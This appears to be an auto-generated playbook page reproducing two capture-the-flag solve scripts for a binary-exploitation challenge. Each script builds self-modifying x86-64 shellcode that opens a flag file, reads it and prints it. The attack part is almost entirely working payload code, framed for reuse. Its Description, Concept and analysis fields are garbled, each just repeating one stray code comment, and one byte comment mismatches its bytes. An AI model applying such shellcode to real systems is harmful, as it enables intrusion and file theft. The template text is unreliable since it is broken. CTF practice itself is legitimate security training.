# solve2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE73E806EFE4FD8C`
> Repository: infobahnctf/CTF-2025
> Original path: pwn/quintuple-read/solves/solve2.py
> Source: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/pwn/quintuple-read/solves/solve2.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF 2025
**Difficulty:** 

## Description

# b"\x48\x89\xec", # mov rsp, rbp (uncomment if rsp is misaligned, but it shouldnt be)

## Concept

# b"\x48\x89\xec", # mov rsp, rbp (uncomment if rsp is misaligned, but it shouldnt be)

## Objective

Use the documented solve2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve2
- binary_exploitation
- solve3

## Phases

### analysis: Review the documented script

# b"\x48\x89\xec", # mov rsp, rbp (uncomment if rsp is misaligned, but it shouldnt be)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve2

Run the documented solve2 script with challenge-specific values.

```python
import os
os.chdir(os.path.dirname(__file__))

start = b"".join([
    b"\x58", # pop rax
    b"\x58", # pop rax
    b"\x58", # pop rax
])

MOVE_PTR = b"\xfe\xc2" # inc dl
INC_VAL = b"\xfe\x02" # inc byte ptr [rdx]

out_payload = bytearray(start)
emulated_payload = bytearray(start)
ext = lambda val: [out_payload.extend(val), emulated_payload.extend(val)]

code = [
    # b"\x48\x89\xec", # mov rsp, rbp (uncomment if rsp is misaligned, but it shouldnt be)
    b"\x6a\x00", # push 0x0
    b"\x48\xb8\x66\x6c\x61\x67\x2e\x74\x78\x74", # movabs rax, 0x78742e67616c662f
    b"\x50", # push rax
    b"\x54", # push rsp
    b"\x6a\x02", # push 2
    b"\x58", # pop rax
    b"\x5f", # pop rdi
    b"\x31\xf6", # xor esi, esi
    b"\x31\xd2", # xor edx, edx
    b"\x0f\x05", # syscall
    b"\x50", # push rax
    b"\x54", # push rsp
    b"\x5e", # pop rsi
    b"\x5f", # pop rdi
    b"\x31\xc0", # xor eax, eax
    b"\xb2\x7f", # mov dl, 0x7f
    b"\x0f\x05", # syscall
    b"\x89\xc2", # mov edx, eax
    b"\xb0\x01", # mov al, 1
    b"\x89\xc7", # mov edi, eax
    b"\x0f\x05", # syscall
    # b"\xf4", # hlt
]
GOAL = b"".join(code)

for i, c in enumerate(GOAL):
    while emulated_payload[i] != GOAL[i]:
        ext(INC_VAL)
        emulated_payload[i] = (emulated_payload[i] + 1) & 0xff
    
    if i != len(GOAL) - 1:
        ext(MOVE_PTR)

ext(
    b"\xc2\x58\x02" # ret 0x258
)

print(hex(len(out_payload)))
print(out_payload[:20])
with open("payload2.bin", "wb") as f:
    f.write(out_payload)
```

**Expected:** The script produces the documented output or exploit result.

### exploitation: solve3

Run the documented solve3 script with challenge-specific values.

```python
import os
os.chdir(os.path.dirname(__file__))

start = b"".join([
    b"\x5b", # pop rbx
    b"\x5b", # pop rbx
    b"\x5b", # pop rbx
    b"\x5b", # pop rbx
])

MOVE_PTR = b"\x80\xc3\x01" # add bl, 1
INC_VAL = b"\x80\x03\x01" # add byte ptr [rbx], 1

out_payload = bytearray(start)
emulated_payload = bytearray(start)
ext = lambda val: [out_payload.extend(val), emulated_payload.extend(val)]

code = [
    # b"\x48\x89\xec", # mov rsp, rbp (uncomment if rsp is misaligned, but it shouldnt be)
    b"\x6a\x00", # push 0x0
    b"\x48\xb8\x66\x6c\x61\x67\x2e\x74\x78\x74", # movabs rax, 0x78742e67616c662f
    b"\x50", # push rax
    b"\x54", # push rsp
    b"\x6a\x02", # push 2
    b"\x58", # pop rax
    b"\x5f", # pop rdi
    b"\x31\xf6", # xor esi, esi
    b"\x31\xd2", # xor edx, edx
    b"\x0f\x05", # syscall
    b"\x50", # push rax
    b"\x54", # push rsp
    b"\x5e", # pop rsi
    b"\x5f", # pop rdi
    b"\x31\xc0", # xor eax, eax
    b"\xb2\x7f", # mov dl, 0x7f
    b"\x0f\x05", # syscall
    b"\x89\xc2", # mov edx, eax
    b"\xb0\x01", # mov al, 1
    b"\x89\xc7", # mov edi, eax
    b"\x0f\x05", # syscall
    # b"\xf4", # hlt
]
GOAL = b"".join(code)

for i, c in enumerate(GOAL):
    while emulated_payload[i] != GOAL[i]:
        ext(INC_VAL)
        emulated_payload[i] = (emulated_payload[i] + 1) & 0xff
    
    if i != len(GOAL) - 1:
        ext(MOVE_PTR)

ext(
    b"\xc3" # ret
)

print(hex(len(out_payload)))
print(out_payload[:20])
with open("payload3.bin", "wb") as f:
    f.write(out_payload)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `infobahnctf/CTF-2025`
- Path: `pwn/quintuple-read/solves/solve2.py`
- Commit: `4fd49c2a87ef83fbb19d5eb674b149c99a43122d`
- URL: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/pwn/quintuple-read/solves/solve2.py
- Source: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/pwn/quintuple-read/solves/solve3.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
